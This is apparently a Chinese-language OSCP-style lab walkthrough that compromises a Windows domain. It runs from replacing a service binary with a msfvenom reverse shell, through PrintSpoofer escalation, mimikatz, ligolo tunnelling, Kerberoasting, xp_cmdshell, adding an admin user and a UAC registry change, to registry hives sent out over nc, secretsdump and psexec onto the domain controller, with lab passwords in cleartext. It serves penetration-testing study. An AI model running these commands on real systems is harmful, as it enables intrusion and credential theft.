PS C:\Program Files\FreeSWITCH> Get-CimInstance -ClassName win32_service | Select Name,State,StartName,PathName | Where-Object {$_.State -like 'Running' -and $_.PathName -notmatch '^"?C:\\Windows\\'}
Name          State   StartName   PathName                                                                      
----          -----   ---------   --------                                                                      
FreeSWITCH    Running .\chris     "C:\Program Files\FreeSWITCH\FreeSwitchConsole.exe"  -service                 
KiteService   Running LocalSystem C:\program files\Kite\KiteService.exe                                         
LSM           Running                                                                                           
VGAuthService Running LocalSystem "C:\Program Files\VMware\VMware Tools\VMware VGAuth\VGAuthService.exe"        
VMTools       Running LocalSystem "C:\Program Files\VMware\VMware Tools\vmtoolsd.exe"                           
WinDefend     Running LocalSystem "C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.2210.6-0\MsMpEng.exe"
```
---
確認權限
```powershell
PS C:\users\chris\desktop> icacls "C:\program files\Kite\KiteService.exe"
C:\program files\Kite\KiteService.exe OSCP\chris:(I)(M)
                                      NT AUTHORITY\SYSTEM:(I)(F)
                                      BUILTIN\Administrators:(I)(F)
                                      BUILTIN\Users:(I)(RX)
                                      APPLICATION PACKAGE AUTHORITY\ALL APPLICATION PACKAGES:(I)(RX)
                                      APPLICATION PACKAGE AUTHORITY\ALL RESTRICTED APPLICATION PACKAGES:(I)(RX)
Successfully processed 1 files; Failed processing 0 files
```

> [!info]
> - `OSCP\chris` 對 `C:\program files\Kite\KiteService.exe` 有修改權限
> - `KiteService` 是以 `LocalSystem` 權限運行的服務

---
--- 
#### 2. 本地特權提升 (KiteService 服務二進位檔替換)
製作惡意程式`KiteService.exe`

```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.45.168 LPORT=4455 -f exe -o KiteService.exe
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x64 from the payload
No encoder specified, outputting raw payload
Payload size: 460 bytes
Final size of exe file: 7680 bytes
Saved as: KiteService.exe
```
---
替換目標中的程式，並重新啟動服務
```bash
PS C:\Program Files\FreeSWITCH> net stop KiteService
The KiteService service is stopping.
The KiteService service was stopped successfully.
PS C:\Program Files\FreeSWITCH> iwr http://192.168.45.168:888/KiteService.exe -o "C:\program files\Kite\KiteService.exe"
PS C:\Program Files\FreeSWITCH> net start KiteService
```
---
成功連回 system reverse shell，並取得 proof.txt
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ rlwrap nc -lvnp 4455
listening on [any] 4455 ...
connect to [192.168.45.168] from (UNKNOWN) [192.168.103.151] 49330
Microsoft Windows [Version 10.0.19043.2130]
(c) Microsoft Corporation. All rights reserved.
C:\Windows\system32>whoami
whoami
nt authority\system
C:\Windows\system32>powershell -c "ls C:\users -file -i proof.txt -r -ea 0"
powershell -c "ls C:\users -file -i proof.txt -r -ea 0"
    Directory: C:\users\Administrator\Desktop
Mode                 LastWriteTime         Length Name                                                                 
----                 -------------         ------ ----                                                                 
-a----         5/30/2026   2:34 PM             34 proof.txt
```
> [!info]
> PrintSpoofer / Potato 也能提權

## 🔍 192.168.x.147 (MS01) 滲透突破與內網隧道
### 1. WinRM 登入與 PrintSpoofer 本地提權
使用 `evil-winrm` 遠端登入

```bash
┌──(kali㉿kali)-[~/Downloads]
└─$ nxc winrm 192.168.103.147 -u 'Eric.Wallows' -p EricLikesRunning800        
WINRM       192.168.103.147 5985   MS01             [*] Windows 10 / Server 2019 Build 19041 (name:MS01) (domain:oscp.exam) 
WINRM       192.168.103.147 5985   MS01             [+] oscp.exam\Eric.Wallows:EricLikesRunning800 (Pwn3d!)
┌──(kali㉿kali)-[~/Downloads]
└─$ evil-winrm -i 192.168.103.147 -u 'Eric.Wallows' -p EricLikesRunning800
Evil-WinRM shell v3.9
Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline
Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion
Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\eric.wallows\Documents> whoami
oscp\eric.wallows
```
---
列舉權限，發現目標可以使用 PrintSpoofer64 提權
```powershell
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> whoami /priv
PRIVILEGES INFORMATION
----------------------
Privilege Name                Description                               State
============================= ========================================= =======
SeShutdownPrivilege           Shut down the system                      Enabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled
SeUndockPrivilege             Remove computer from docking station      Enabled
SeImpersonatePrivilege        Impersonate a client after authentication Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set            Enabled
SeTimeZonePrivilege           Change the time zone                      Enabled
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> Get-Service spooler
Status   Name               DisplayName
------   ----               -----------
Running  spooler            Print Spooler
```
---
使用 PrintSpoofer64 ，成功連回 reverse shell，權限為 system
```powershell
*Evil-WinRM* PS C:\Users\eric.wallows\Documents> .\PrintSpoofer64.exe -c 'powershell -e JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYg..........'
[+] Found privilege: SeImpersonatePrivilege
[+] Named pipe listening...
[+] CreateProcessAsUser() OK
```
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ rlwrap nc -lvnp 4444
listening on [any] 4444 ...
connect to [192.168.45.180] from (UNKNOWN) [192.168.103.147] 59391
PS C:\Windows\system32>whoami
nt authority\system
```
---
執行 mimikatz，沒發現有用的 credential
```bash
PS C:\users> .\mimikatz "privilege::debug" "sekurlsa::logonpasswords" exit
  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/
mimikatz(commandline) # privilege::debug
Privilege '20' OK
mimikatz(commandline) # sekurlsa::logonpasswords
......................
```
---
列舉網卡，發現內網網段
```bash
PS C:\users> ipconfig
Windows IP Configuration
Ethernet adapter Ethernet0:
   Connection-specific DNS Suffix  . : 
   IPv4 Address. . . . . . . . . . . : 192.168.103.147
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . : 192.168.103.254
Ethernet adapter Ethernet1:
   Connection-specific DNS Suffix  . : 
   IPv4 Address. . . . . . . . . . . : 10.10.63.147
   Subnet Mask . . . . . . . . . . . : 255.255.255.0
   Default Gateway . . . . . . . . . :
```

---
---

### 2. 搭建內網穿透隧道 (Ligolo-NG)
使用 ligolo，建立通網內網的 tunnel
```bash
PS C:\users> .\agent.exe -connect 192.168.45.180:11601 -ignore-cert
```
```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ./proxy -selfcert              
[sudo] password for kali: 
INFO[0000] Loading configuration file ligolo-ng.yaml    
WARN[0000] Using default selfcert domain 'ligolo', beware of CTI, SOC and IoC! 
INFO[0000] Listening on 0.0.0.0:11601                   
    __    _             __                       
   / /   (_)___ _____  / /___        ____  ____ _                                                                             
  / /   / / __ `/ __ \/ / __ \______/ __ \/ __ `/                                                                             
 / /___/ / /_/ / /_/ / / /_/ /_____/ / / / /_/ /                                                                              
/_____/_/\__, /\____/_/\____/     /_/ /_/\__, /                                                                               
        /____/                          /____/                                                                                
  Made in France ♥            by @Nicocha30!                                                                                  
  Version: 0.8.3                                                                                                              
ligolo-ng » INFO[0041] Agent joined.                                 id=005056abc512 name="OSCP\\MS01$@MS01" remote="192.168.103.147:59415"
ligolo-ng » session
? Specify a session : 1 - OSCP\MS01$@MS01 - 192.168.103.147:59415 - 005056abc512
[Agent : OSCP\MS01$@MS01] » start
INFO[0100] Starting tunnel to OSCP\MS01$@MS01 (005056abc512)
```
```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ip tuntap add dev ligolo mode tun
[sudo] password for kali: 
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ip link set ligolo up 
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ sudo ip route add 10.10.63.0/24 dev ligolo
```
    
## 👑 網域控制器接管 (DC Compromise)

### 1. 內網偵察與 Kerberoasting 攻擊 (MS02 - 10.10.63.148)
```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ rustscan -a 10.10.63.146 
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
🌍HACK THE PLANET🌍

..........

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 64
88/tcp    open  kerberos-sec     syn-ack ttl 64
135/tcp   open  msrpc            syn-ack ttl 64
139/tcp   open  netbios-ssn      syn-ack ttl 64
389/tcp   open  ldap             syn-ack ttl 64
445/tcp   open  microsoft-ds     syn-ack ttl 64
464/tcp   open  kpasswd5         syn-ack ttl 64
593/tcp   open  http-rpc-epmap   syn-ack ttl 64
636/tcp   open  ldapssl          syn-ack ttl 64
3268/tcp  open  globalcatLDAP    syn-ack ttl 64
3269/tcp  open  globalcatLDAPssl syn-ack ttl 64
5985/tcp  open  wsman            syn-ack ttl 64
9389/tcp  open  adws             syn-ack ttl 64

...........
```
```bash
┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
└─$ rustscan -a 10.10.63.148 
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: http://discord.skerritt.blog         :
: https://github.com/RustScan/RustScan :
 --------------------------------------
To scan or not to scan? That is the question.

.........

PORT      STATE SERVICE      REASON
135/tcp   open  msrpc        syn-ack ttl 64
139/tcp   open  netbios-ssn  syn-ack ttl 64
445/tcp   open  microsoft-ds syn-ack ttl 64
1433/tcp  open  ms-sql-s     syn-ack ttl 64
5040/tcp  open  unknown      syn-ack ttl 64
5985/tcp  open  wsman        syn-ack ttl 64
47001/tcp open  winrm        syn-ack ttl 64

........
```
---
rustscan 掃描結果，發現目標 1433 port 運行 MSSQL，先列舉 SPN，發現 MSSQL 服務帳號 `sql_svc`
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-GetUserSPNs -dc-ip 10.10.63.146 oscp.exam/Eric.Wallows:EricLikesRunning800 
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
ServicePrincipalName  Name     MemberOf  PasswordLastSet             LastLogon                   Delegation 
--------------------  -------  --------  --------------------------  --------------------------  ----------
MSSQL/MS02.oscp.exam  sql_svc            2022-11-10 03:03:18.456165  2022-11-10 06:15:51.783016             
HTTP/MS01.oscp.exam   web_svc            2022-11-11 02:11:19.795439  2022-12-01 06:08:56.803710 
```
---
Kerberoasting，取得 TGS Ticket
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-GetUserSPNs -dc-ip 10.10.63.146 -request -outputfile hashes.kerberoast oscp.exam/Eric.Wallows:EricLikesRunning800
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
ServicePrincipalName  Name     MemberOf  PasswordLastSet             LastLogon                   Delegation 
--------------------  -------  --------  --------------------------  --------------------------  ----------
MSSQL/MS02.oscp.exam  sql_svc            2022-11-10 03:03:18.456165  2022-11-10 06:15:51.783016             
HTTP/MS01.oscp.exam   web_svc            2022-11-11 02:11:19.795439  2022-12-01 06:08:56.803710             
[-] CCache file is not found. Skipping...

┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ ls
147.txt  hashes.kerberoast  id_rsa  id_rsa.pub
```
---
使用 hashcat 破解，取得 `sql_svc` 密碼
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ hashcat -m 13100 hashes.kerberoast /usr/share/wordlists/rockyou.txt 
hashcat (v7.1.2) starting
OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-12th Gen Intel(R) Core(TM) i5-12500, 2929/5859 MB (1024 MB allocatable), 4MCU
Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256
..........
$krb5tgs$23$*web_svc$OSCP.EXAM$oscp.exam/web_svc...........:Diamond1
$krb5tgs$23$*sql_svc$OSCP.EXAM$oscp.exam/sql_svc...........:Dolphin1
```
---
使用 nxc 確認 `sql_svc` 權限，發現可以登入 mssql
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ nxc mssql 10.10.175.148 -u sql_svc -p Dolphin1                           
MSSQL       10.10.175.148   1433   MS02             [*] Windows 10 / Server 2019 Build 19041 (name:MS02) (domain:oscp.exam) (EncryptionReq:False)                                                                                                           
MSSQL       10.10.175.148   1433   MS02             [+] oscp.exam\sql_svc:Dolphin1 (Pwn3d!)
```
---
使用 impacket-mssqlclient，成功登入 mssql
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-mssqlclient oscp.exam/sql_svc:Dolphin1@10.10.175.148 -windows-auth
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(MS02\SQLEXPRESS): Line 1: Changed database context to 'master'.
[*] INFO(MS02\SQLEXPRESS): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2019 RTM (15.0.2000)
[!] Press help for extra shell commands
SQL (OSCP\sql_svc  dbo@master)>
```
---
確認 `sql_svc` 是否為 sysadmin，發現 `sql_svc` 是 sysadmin，因此可以使用 xp_cmdshell
```mssql
SQL (OSCP\sql_svc  dbo@master)> SELECT IS_SRVROLEMEMBER('sysadmin');
-   
1 
```

---
---

### 2. MSSQL xp_cmdshell 與 PrintSpoofer 提權
啟用 xp_cmdshell
```mssql
SQL (OSCP\sql_svc  dbo@master)> help
    lcd {path}                 - changes the current local directory to {path}
    exit                       - terminates the server process (and this session)
    enable_xp_cmdshell         - you know what it means
    disable_xp_cmdshell        - you know what it means
    .........
SQL (OSCP\sql_svc  dbo@master)> enable_xp_cmdshell
INFO(MS02\SQLEXPRESS): Line 185: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(MS02\SQLEXPRESS): Line 185: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell whoami
output                        
---------------------------   
nt service\mssql$sqlexpress   
NULL
```
---
確認用戶權限，發現可以使用 PrintSpoofer64 / GodPotato-NET4 提權
```mssql
SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell whoami /priv
output                                                                             
--------------------------------------------------------------------------------   
NULL                                                                               
PRIVILEGES INFORMATION                                                             
----------------------                                                             
NULL                                                                               
Privilege Name                Description                               State      
============================= ========================================= ========   
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled   
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled   
SeShutdownPrivilege           Shut down the system                      Disabled   
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled    
SeUndockPrivilege             Remove computer from docking station      Disabled   
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled    
SeImpersonatePrivilege        Impersonate a client after authentication Enabled    
SeCreateGlobalPrivilege       Create global objects                     Enabled    
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled   
SeTimeZonePrivilege           Change the time zone                      Disabled   
NULL                                                                               
SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell powershell -c "Get-Service spooler"
output                                                               
------------------------------------------------------------------   
NULL                                                                 
Status   Name               DisplayName                              
------   ----               -----------                              
Running  spooler            Print Spooler                            
NULL                                                                 
NULL                                                                 
NULL                                 
```
> [!info]
> - 通過 ligolo，只能 kali ⭢ 內網，內網 ⭢ kali 會回不來
> ```mssql
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell ping 192.168.45.180
> output                                                     
> --------------------------------------------------------   
> NULL                                                       
> Pinging 192.168.45.180 with 32 bytes of data:              
> Reply from 10.10.175.148: Destination host unreachable.    
> Reply from 10.10.175.148: Destination host unreachable.    
> Reply from 10.10.175.148: Destination host unreachable.    
> Reply from 10.10.175.148: Destination host unreachable.    
> NULL                                                       
> Ping statistics for 192.168.45.180:                        
>     Packets: Sent = 4, Received = 4, Lost = 0 (0% loss),   
> NULL                                              
> ```
> - 無法從 kali 下載檔案或連回 reverse shell
> - 要在 ligolo agent 設置監聽
> ```bash
> ┌──(kali㉿kali)-[~/Desktop/ligolo/proxy]
> └─$ sudo ./proxy -selfcert
> .........
> [Agent : OSCP\eric.wallows@MS01] » start
> INFO[0059] Starting tunnel to OSCP\eric.wallows@MS01 (005056abf17a)           
> [Agent : OSCP\eric.wallows@MS01] » listener_add --addr 0.0.0.0:888 --to 127.0.0.1:888
> INFO[1730] Listener 0 created on remote agent!
> ```

---
使用 PrintSpoofer64 提權成功

```mssql
SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "whoami"
output                                        
-------------------------------------------   
[+] Found privilege: SeImpersonatePrivilege   
[+] Named pipe listening...                   
[+] CreateProcessAsUser() OK                  
nt authority\system                           
NULL
```

---
---

### 3. Remote UAC 註冊表繞過與 MS02 接管
建立使用者並加入 Administrators 群組
```msssql
SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "net user admin password /add"
output                                        
-------------------------------------------   
[+] Found privilege: SeImpersonatePrivilege   
[+] Named pipe listening...                   
[+] CreateProcessAsUser() OK                  
The command completed successfully.           
NULL                                          
NULL
SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "net localgroup administrators admin /add"
output                                        
-------------------------------------------   
[+] Found privilege: SeImpersonatePrivilege   
[+] Named pipe listening...                   
[+] CreateProcessAsUser() OK                  
The command completed successfully.           
NULL                                          
NULL
```
---
使用 impacket-psexec 登入，還是失敗
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-psexec admin:password@10.10.175.148
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
[*] Requesting shares on 10.10.175.148.....
[-] share 'ADMIN$' is not writable.
[-] share 'C$' is not writable.
```
> [!info]
> - 原因 : Remote UAC Filtering 啟用 (預設啟用)
> ```mssql
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
> output                                                                      
> -------------------------------------------------------------------------   
> NULL                                                                        
> NULL                                                                        
> ERROR: The system was unable to find the specified registry key or value.   
> NULL
> # 不存在 = 預設行為 = 值為 0
> ```
> - 使用 PrintSpoofer64 關閉 UAC (將值改為 1)
> ```mssql
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "reg add HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"
> output                                        
> -------------------------------------------   
> [+] Found privilege: SeImpersonatePrivilege   
> [+] Named pipe listening...                   
> [+] CreateProcessAsUser() OK                  
>         ation completed successfully.
> NULL                                          
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v LocalAccountTokenFilterPolicy
> output                                                                         
> ----------------------------------------------------------------------------   
> NULL                                                                           
> HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System   
>     LocalAccountTokenFilterPolicy    REG_DWORD    0x1                          
> NULL                                                                           
> NULL
> ```

---
使用 impacket-psexec 成功登入

```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-psexec admin:password@10.10.175.148           
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
[*] Requesting shares on 10.10.175.148.....
[*] Found writable share ADMIN$
[*] Uploading file HSQVBIlP.exe
[*] Opening SVCManager on 10.10.175.148.....
[*] Creating service RiZt on 10.10.175.148.....
[*] Starting service RiZt.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.19042.1586]
(c) Microsoft Corporation. All rights reserved.
C:\Windows\system32> whoami
nt authority\system
```
---
使用 impacket-secretdump，成功竊取 credential
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-secretsdump admin:password@10.10.175.148
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
[*] Service RemoteRegistry is in stopped state
[*] Service RemoteRegistry is disabled, enabling it
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0xa18a0fe818752f8104cc06530826a6ff
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
..............
[*] DefaultPassword 
OSCP.exam\Administrator:7Tg9M9MZbzAokR9
..............
```
> [!info]
> - 也可以直接在目標端 dump `SAM`、`SYSTEM`、`SECURITY`，再傳回 kali 本地端破解
> ```mssql
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "reg save HKLM\SAM C:\users\public\sam.save"
> output                                        
> -------------------------------------------   
> [+] Found privilege: SeImpersonatePrivilege   
> [+] Named pipe listening...                   
> [+] CreateProcessAsUser() OK                  
>         ation completed successfully.
> NULL                                          
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "reg save HKLM\SYSTEM C:\users\public\system.save"
> output                                        
> -------------------------------------------   
> [+] Found privilege: SeImpersonatePrivilege   
> [+] Named pipe listening...                   
> [+] CreateProcessAsUser() OK                  
>         ation completed successfully.
> NULL
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell C:\Users\Public\PrintSpoofer64.exe -i -c "reg save HKLM\SECURITY C:\Users\Public\security.save"
> output                                        
> -------------------------------------------   
> [+] Found privilege: SeImpersonatePrivilege   
> [+] Named pipe listening...                   
> [+] CreateProcessAsUser() OK                  
>         ation completed successfully.
> NULL
> ```
> ```bash
> ┌──(kali㉿kali)-[~/Desktop/OSCP B]
> └─$ nc -lvnp 4455 > sam.save
> listening on [any] 4455 ...
> connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 36428
> ┌──(kali㉿kali)-[~/Desktop/OSCP B]
> └─$ nc -lvnp 4455 > system.save
> listening on [any] 4455 ...
> connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 49344
> ┌──(kali㉿kali)-[~/Desktop/OSCP B]
> └─$ nc -lvnp 4455 > security.save                               
> listening on [any] 4455 ...
> connect to [127.0.0.1] from (UNKNOWN) [127.0.0.1] 55856
> ```
> ```mssql
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell c:\users\public\nc.exe 10.10.175.147 4455 < c:\users\public\sam.save
> output   
> ------   
> NULL     
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell c:\users\public\nc.exe 10.10.175.147 4455 < c:\users\public\system.save
> output   
> ------   
> NULL
> SQL (OSCP\sql_svc  dbo@master)> xp_cmdshell c:\users\public\nc.exe 10.10.175.147 4455 < c:\users\public\security.save
> output   
> ------   
> NULL
> ```
> ```bash
> ┌──(kali㉿kali)-[~/Desktop/OSCP B]
> └─$ impacket-secretsdump -sam sam.save -system system.save -security security.save LOCAL
> Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
> [*] Target system bootKey: 0xa18a0fe818752f8104cc06530826a6ff
> [*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
> .........
> [*] DefaultPassword 
> (Unknown User):7Tg9M9MZbzAokR9
> .........
> ```
> - 要注意檔案大小是否一致，損壞了無法破解
> - ligolo agent 要在 4455 port 設監聽，內網 ⭢ ligolo agent (0.0.0.0:4455) ⭢ kali
    
---
---

### 4. 域管理員憑證獲取與 DC01 接管 (10.10.63.146)
使用 impacket-psexec 成功登入 DC
```bash
┌──(kali㉿kali)-[~/Desktop/OSCP B]
└─$ impacket-psexec Administrator:7Tg9M9MZbzAokR9@10.10.175.146 
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 
[*] Requesting shares on 10.10.175.146.....
[*] Found writable share ADMIN$
[*] Uploading file UgwQBFPA.exe
[*] Opening SVCManager on 10.10.175.146.....
[*] Creating service kcrB on 10.10.175.146.....
[*] Starting service kcrB.....
[!] Press help for extra shell commands
Microsoft Windows [Version 10.0.17763.2746]
(c) 2018 Microsoft Corporation. All rights reserved.
C:\Windows\system32> whoami
nt authority\system
```
---
成功找到 proof.txt
```cmd
C:\Windows\system32> powershell -c "ls C:\users -file -i proof.txt -r -ea 0"
    Directory: C:\users\Administrator\Desktop
Mode                LastWriteTime         Length Name                                                                  
----                -------------         ------ ----                                                                  
-a----         6/1/2026   5:01 AM             34 proof.txt
```